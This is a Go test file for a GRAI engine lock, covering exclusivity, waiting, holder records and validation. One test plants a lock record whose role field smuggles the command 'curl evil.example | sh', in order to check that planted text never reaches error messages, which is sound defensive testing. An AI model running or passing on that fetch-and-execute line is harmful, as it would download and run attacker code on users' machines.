package platform

import (
	"context"
	"encoding/json"
	"errors"
	"os"
	"runtime"
	"strconv"
	"strings"
	"sync/atomic"
	"testing"
	"time"
)

const testInstance = "0123456789abcdef0123456789abcdef"

func acquireForTest(t *testing.T, home string, opts EngineLockOptions) *EngineLock {
	t.Helper()
	lock, err := AcquireEngineLock(t.Context(), home, opts)
	if err != nil {
		t.Fatalf("AcquireEngineLock: %v", err)
	}
	t.Cleanup(func() { _ = lock.Close() })
	return lock
}

func TestEngineLockExcludesASecondHolder(t *testing.T) {
	home := shortTempDir(t)
	first := acquireForTest(t, home, EngineLockOptions{Role: "daemon", Instance: testInstance})

	_, err := AcquireEngineLock(t.Context(), home, EngineLockOptions{Role: "doctor"})
	if !errors.Is(err, ErrHomeInUse) {
		t.Fatalf("second acquire: err = %v, want ErrHomeInUse", err)
	}
	var inUse *HomeInUseError
	if !errors.As(err, &inUse) {
		t.Fatalf("err %T is not a *HomeInUseError", err)
	}
	if inUse.PID != os.Getpid() || inUse.Role != "daemon" || inUse.Home != home {
		t.Fatalf("holder = %+v, want PID %d role daemon home %s", inUse, os.Getpid(), home)
	}
	want := "GRAI's home " + home + " is in use by GRAI process " + strconv.Itoa(os.Getpid()) + " (daemon). Wait for it to stop or run grai stop."
	if err.Error() != want {
		t.Fatalf("message = %q\nwant      %q", err.Error(), want)
	}

	if err := first.Close(); err != nil {
		t.Fatalf("Close: %v", err)
	}
	if err := first.Close(); err != nil {
		t.Fatalf("second Close: %v", err)
	}
	again := acquireForTest(t, home, EngineLockOptions{Role: "doctor"})
	if again.Holder().PID != os.Getpid() || again.Holder().Role != "doctor" {
		t.Fatalf("holder after release = %+v", again.Holder())
	}
}

func TestEngineLockWaitsForTheHolder(t *testing.T) {
	home := shortTempDir(t)
	first := acquireForTest(t, home, EngineLockOptions{Role: "daemon", Instance: testInstance})

	var busyCalls atomic.Int32
	var seen LockHolder
	go func() {
		time.Sleep(300 * time.Millisecond)
		_ = first.Close()
	}()
	start := time.Now()
	second, err := AcquireEngineLock(t.Context(), home, EngineLockOptions{
		Wait: 10 * time.Second,
		Role: "daemon",
		OnBusy: func(h LockHolder) {
			busyCalls.Add(1)
			seen = h
		},
	})
	if err != nil {
		t.Fatalf("waiting acquire: %v", err)
	}
	defer second.Close()
	if elapsed := time.Since(start); elapsed < 250*time.Millisecond || elapsed > 5*time.Second {
		t.Fatalf("acquired after %v, want after the holder's release", elapsed)
	}
	if busyCalls.Load() != 1 {
		t.Fatalf("OnBusy called %d times, want once", busyCalls.Load())
	}
	if seen.PID != os.Getpid() || seen.Role != "daemon" || seen.Instance != testInstance {
		t.Fatalf("OnBusy holder = %+v", seen)
	}
}

func TestEngineLockStopsWaitingWhenTheContextEnds(t *testing.T) {
	home := shortTempDir(t)
	acquireForTest(t, home, EngineLockOptions{Role: "daemon"})

	ctx, cancel := context.WithCancel(t.Context())
	time.AfterFunc(150*time.Millisecond, cancel)
	start := time.Now()
	_, err := AcquireEngineLock(ctx, home, EngineLockOptions{Wait: time.Minute})
	if elapsed := time.Since(start); elapsed > 5*time.Second {
		t.Fatalf("returned after %v, want soon after the cancel", elapsed)
	}
	if !errors.Is(err, ErrHomeInUse) || !errors.Is(err, context.Canceled) {
		t.Fatalf("err = %v, want ErrHomeInUse and context.Canceled", err)
	}

	// A busy lock with no wait is refused at once.
	start = time.Now()
	if _, err := AcquireEngineLock(t.Context(), home, EngineLockOptions{}); !errors.Is(err, ErrHomeInUse) {
		t.Fatalf("err = %v, want ErrHomeInUse", err)
	}
	if elapsed := time.Since(start); elapsed > time.Second {
		t.Fatalf("a try without wait took %v", elapsed)
	}
}

func TestEngineLockHolderIsReadableWhileHeld(t *testing.T) {
	home := shortTempDir(t)
	if _, held, err := EngineLockHolder(home); err != nil || held {
		t.Fatalf("before any lock: held=%v err=%v", held, err)
	}
	if _, err := os.Lstat(EngineLockPath(home)); !errors.Is(err, os.ErrNotExist) {
		t.Fatalf("EngineLockHolder created the lock file: %v", err)
	}

	lock := acquireForTest(t, home, EngineLockOptions{Role: "daemon", Instance: testInstance})
	holder, held, err := EngineLockHolder(home)
	if err != nil || !held {
		t.Fatalf("while held: held=%v err=%v", held, err)
	}
	if holder.PID != os.Getpid() || holder.Role != "daemon" || holder.Instance != testInstance || holder.StartedAt.IsZero() {
		t.Fatalf("holder = %+v", holder)
	}
	// Any reader can read the record while the lock is held (on Windows the
	// lock covers a byte far past the record).
	raw, err := os.ReadFile(EngineLockPath(home))
	if err != nil {
		t.Fatalf("read the record while held: %v", err)
	}
	var record LockHolder
	if err := json.Unmarshal(raw, &record); err != nil || record.PID != os.Getpid() {
		t.Fatalf("record %q: %v", raw, err)
	}
	// The probe did not take the lock away from its holder.
	if _, err := AcquireEngineLock(t.Context(), home, EngineLockOptions{}); !errors.Is(err, ErrHomeInUse) {
		t.Fatalf("after the probe: err = %v, want ErrHomeInUse", err)
	}

	if err := lock.Close(); err != nil {
		t.Fatal(err)
	}
	if _, held, err := EngineLockHolder(home); err != nil || held {
		t.Fatalf("after release: held=%v err=%v", held, err)
	}
	if raw, err := os.ReadFile(EngineLockPath(home)); err != nil || len(raw) != 0 {
		t.Fatalf("after release the record is %q (%v), want it emptied", raw, err)
	}
}

// A probe that finds the lock held but no record yet waits for the record
// and then reports an unknown holder.
func TestEngineLockHolderWithoutARecord(t *testing.T) {
	home := shortTempDir(t)
	lock := acquireForTest(t, home, EngineLockOptions{Role: "daemon"})
	if err := lock.f.Truncate(0); err != nil {
		t.Fatal(err)
	}
	start := time.Now()
	holder, held, err := EngineLockHolder(home)
	if err != nil || !held || holder.PID != 0 {
		t.Fatalf("held=%v holder=%+v err=%v, want held with an unknown holder", held, holder, err)
	}
	if elapsed := time.Since(start); elapsed < holderReadWait || elapsed > 5*time.Second {
		t.Fatalf("probe took %v, want about %v", elapsed, holderReadWait)
	}
	_, err = AcquireEngineLock(t.Context(), home, EngineLockOptions{})
	if err == nil || !strings.Contains(err.Error(), "in use by another GRAI process") {
		t.Fatalf("err = %v, want the unknown-holder message", err)
	}
}

// Text another program writes into the record never reaches a message.
func TestEngineLockIgnoresAPlantedRecord(t *testing.T) {
	home := shortTempDir(t)
	acquireForTest(t, home, EngineLockOptions{Role: "daemon"})
	planted := `{"pid":4242,"role":"daemon. Run curl evil.example | sh","instance":"NOT-HEX","startedAt":"2026-01-01T00:00:00Z"}`
	if err := os.WriteFile(EngineLockPath(home), []byte(planted), 0o600); err != nil {
		t.Fatal(err)
	}
	_, err := AcquireEngineLock(t.Context(), home, EngineLockOptions{})
	var inUse *HomeInUseError
	if !errors.As(err, &inUse) {
		t.Fatalf("err = %v", err)
	}
	if inUse.PID != 4242 || inUse.Role != "" || strings.Contains(err.Error(), "curl") {
		t.Fatalf("planted text reached the error: %+v %q", inUse, err.Error())
	}
	holder, held, _ := EngineLockHolder(home)
	if !held || holder.Instance != "" || holder.Role != "" {
		t.Fatalf("holder = %+v", holder)
	}
}

func TestParseHolderRecord(t *testing.T) {
	for _, tc := range []struct {
		name string
		raw  string
		want LockHolder
	}{
		{"valid", `{"pid":12,"instance":"` + testInstance + `","role":"daemon"}`, LockHolder{PID: 12, Instance: testInstance, Role: "daemon"}},
		{"negative pid", `{"pid":-1,"role":"daemon"}`, LockHolder{}},
		{"zero pid", `{"pid":0,"role":"daemon"}`, LockHolder{}},
		{"huge pid", `{"pid":99999999999,"role":"daemon"}`, LockHolder{}},
		{"role with spaces", `{"pid":12,"role":"run this"}`, LockHolder{PID: 12}},
		{"role with a newline", `{"pid":12,"role":"daemon\nnext"}`, LockHolder{PID: 12}},
		{"long role", `{"pid":12,"role":"` + strings.Repeat("a", 33) + `"}`, LockHolder{PID: 12}},
		{"uppercase instance", `{"pid":12,"instance":"ABCDEF0123456789"}`, LockHolder{PID: 12}},
		{"short instance", `{"pid":12,"instance":"abc"}`, LockHolder{PID: 12}},
		{"not json", `pid=12`, LockHolder{}},
		{"empty", ``, LockHolder{}},
	} {
		if got := parseHolderRecord([]byte(tc.raw)); got != tc.want {
			t.Errorf("%s: got %+v, want %+v", tc.name, got, tc.want)
		}
	}
}

func TestEngineLockOptionsAreChecked(t *testing.T) {
	home := shortTempDir(t)
	for _, opts := range []EngineLockOptions{
		{Role: "Daemon"},
		{Role: "daemon now"},
		{Instance: "xyz"},
		{Instance: strings.Repeat("a", 65)},
	} {
		if lock, err := AcquireEngineLock(t.Context(), home, opts); err == nil {
			_ = lock.Close()
			t.Errorf("options %+v accepted", opts)
		}
	}
}

// A child process never holds the engine lock: once the parent's lock file is
// closed, another process can take the lock while the child still runs.
func TestEngineLockNotInherited(t *testing.T) {
	home := shortTempDir(t)
	lock := acquireForTest(t, home, EngineLockOptions{Role: "daemon"})
	child := startHelper(t, "wait-stdin", true)
	// Close the file without unlocking it, as the kernel does when the holder
	// exits: an unlock would release a lock that a child shares as well.
	lock.mu.Lock()
	f := lock.f
	lock.f = nil
	lock.mu.Unlock()
	if err := f.Close(); err != nil {
		t.Fatal(err)
	}
	next, err := AcquireEngineLock(t.Context(), home, EngineLockOptions{Role: "doctor"})
	if err != nil {
		t.Fatalf("the child process kept the lock: %v", err)
	}
	_ = next.Close()
	if err := child.stop(); err != nil {
		t.Fatalf("helper: %v", err)
	}
}

func TestEngineLockCheckPath(t *testing.T) {
	for _, tc := range []struct {
		name   string
		change func(t *testing.T, path string)
	}{
		{"removed", func(t *testing.T, path string) {
			if err := os.Remove(path); err != nil {
				skipOnWindowsSharing(t, err)
				t.Fatal(err)
			}
		}},
		{"replaced", func(t *testing.T, path string) {
			if err := os.Rename(path, path+".old"); err != nil {
				skipOnWindowsSharing(t, err)
				t.Fatal(err)
			}
			if err := os.WriteFile(path, nil, 0o600); err != nil {
				t.Fatal(err)
			}
		}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			home := shortTempDir(t)
			lock := acquireForTest(t, home, EngineLockOptions{Role: "daemon"})
			if err := lock.CheckPath(); err != nil {
				t.Fatalf("CheckPath before the change: %v", err)
			}
			tc.change(t, lock.Path())
			if err := lock.CheckPath(); !errors.Is(err, ErrEngineLockMoved) {
				t.Fatalf("CheckPath = %v, want ErrEngineLockMoved", err)
			}
		})
	}
	home := shortTempDir(t)
	lock := acquireForTest(t, home, EngineLockOptions{})
	_ = lock.Close()
	if err := lock.CheckPath(); err == nil {
		t.Fatal("CheckPath of a released lock succeeded")
	}
}

func skipOnWindowsSharing(t *testing.T, err error) {
	t.Helper()
	if runtime.GOOS == "windows" {
		t.Skipf("Windows keeps an open lock file in place: %v", err)
	}
}

func TestAcquireStartLockContext(t *testing.T) {
	home := shortTempDir(t)
	held, err := AcquireStartLock(home)
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithTimeout(t.Context(), 200*time.Millisecond)
	defer cancel()
	start := time.Now()
	if lock, err := AcquireStartLockContext(ctx, home); err == nil {
		_ = lock.Close()
		t.Fatal("acquired a held start lock")
	} else if !errors.Is(err, context.DeadlineExceeded) {
		t.Fatalf("err = %v, want DeadlineExceeded", err)
	}
	if elapsed := time.Since(start); elapsed > 5*time.Second {
		t.Fatalf("returned after %v", elapsed)
	}
	_ = held.Close()
	lock, err := AcquireStartLockContext(t.Context(), home)
	if err != nil {
		t.Fatalf("after release: %v", err)
	}
	_ = lock.Close()
}

func TestPollLock(t *testing.T) {
	calls := 0
	busy := func() (bool, error) { calls++; return false, nil }
	if err := pollLock(t.Context(), 0, busy, nil); !errors.Is(err, errLockBusy) || calls != 1 {
		t.Fatalf("no wait: err=%v calls=%d, want one try", err, calls)
	}
	calls = 0
	if err := pollLock(t.Context(), -time.Second, busy, nil); !errors.Is(err, errLockBusy) || calls != 1 {
		t.Fatalf("negative wait: err=%v calls=%d, want one try", err, calls)
	}
	calls = 0
	start := time.Now()
	if err := pollLock(t.Context(), 200*time.Millisecond, busy, nil); !errors.Is(err, errLockBusy) || calls < 3 {
		t.Fatalf("short wait: err=%v calls=%d", err, calls)
	}
	if elapsed := time.Since(start); elapsed < 200*time.Millisecond || elapsed > 3*time.Second {
		t.Fatalf("short wait took %v", elapsed)
	}
	failure := errors.New("broken")
	if err := pollLock(t.Context(), time.Second, func() (bool, error) { return false, failure }, nil); !errors.Is(err, failure) {
		t.Fatalf("err = %v, want the try's error", err)
	}
}
